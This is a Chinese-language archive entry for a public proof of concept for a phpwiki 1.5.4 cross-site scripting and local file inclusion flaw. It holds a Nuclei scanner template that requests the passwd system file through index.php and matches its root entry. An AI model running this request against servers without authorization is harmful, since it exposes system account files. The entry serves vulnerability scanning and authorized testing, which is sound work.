---
title: 'phpwiki-lfi: phpwiki 1.5.4 - Cross-Site Scripting/Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: phpwiki
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpwiki-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Hyg40c4plYqczkT8CJtjgEuuYMVNkc9wGixNPdylWB3D1US3QkXBrKCFl1be6YLtXzbImB-n2SVd1SpPkqXlDQfowyhc1tGVvpUQGuItnM0iuf2sXd_zrIU
references:
- https://www.exploit-db.com/exploits/38027
- https://vulners.com/seebug/SSV:89298
- https://docs.escape.tech/documentation/platform/vulnerabilities/phpwiki_lfi/
- https://github.com/projectdiscovery/nuclei-templates/issues/2927
- https://qkl.seebug.org/appdir/PhpWiki
---

# phpwiki-lfi: phpwiki 1.5.4 - Cross-Site Scripting/Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Hyg40c4plYqczkT8CJtjgEuuYMVNkc9wGixNPdylWB3D1US3QkXBrKCFl1be6YLtXzbImB-n2SVd1SpPkqXlDQfowyhc1tGVvpUQGuItnM0iuf2sXd_zrIU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpwiki
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

phpwiki 1.5.4 is vulnerable to cross-site scripting and local file inclusion, and allows remote unauthenticated attackers to include and return the content of locally stored files via the 'index.php' endpoint.

## PoC

```yaml
id: phpwiki-lfi

info:
  name: phpwiki 1.5.4 - Cross-Site Scripting/Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: phpwiki 1.5.4 is vulnerable to cross-site scripting and local file inclusion, and allows remote unauthenticated attackers to include and return the content of locally stored files via the 'index.php' endpoint.
  reference:
    - https://www.exploit-db.com/exploits/38027
  metadata:
    max-request: 1
  tags: xss,edb,phpwiki,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/phpwiki/index.php/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008b40c46c041a87e81370dc69b244e13f7839ac284521ad317b47ca7b460be487022100c3e89e1cd65a9120ea8a950e32b6c5891d13ececf9fa56e331050eb474567317:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phpwiki-lfi-phpwiki-1-5-4-cross-site-scripting-local-file-inclusion.yaml`](../../pocs/2025/2025_phpwiki-lfi-phpwiki-1-5-4-cross-site-scripting-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpwiki-lfi.yaml
- https://www.exploit-db.com/exploits/38027
- https://vulners.com/seebug/SSV:89298
- https://docs.escape.tech/documentation/platform/vulnerabilities/phpwiki_lfi/
- https://github.com/projectdiscovery/nuclei-templates/issues/2927
- https://qkl.seebug.org/appdir/PhpWiki
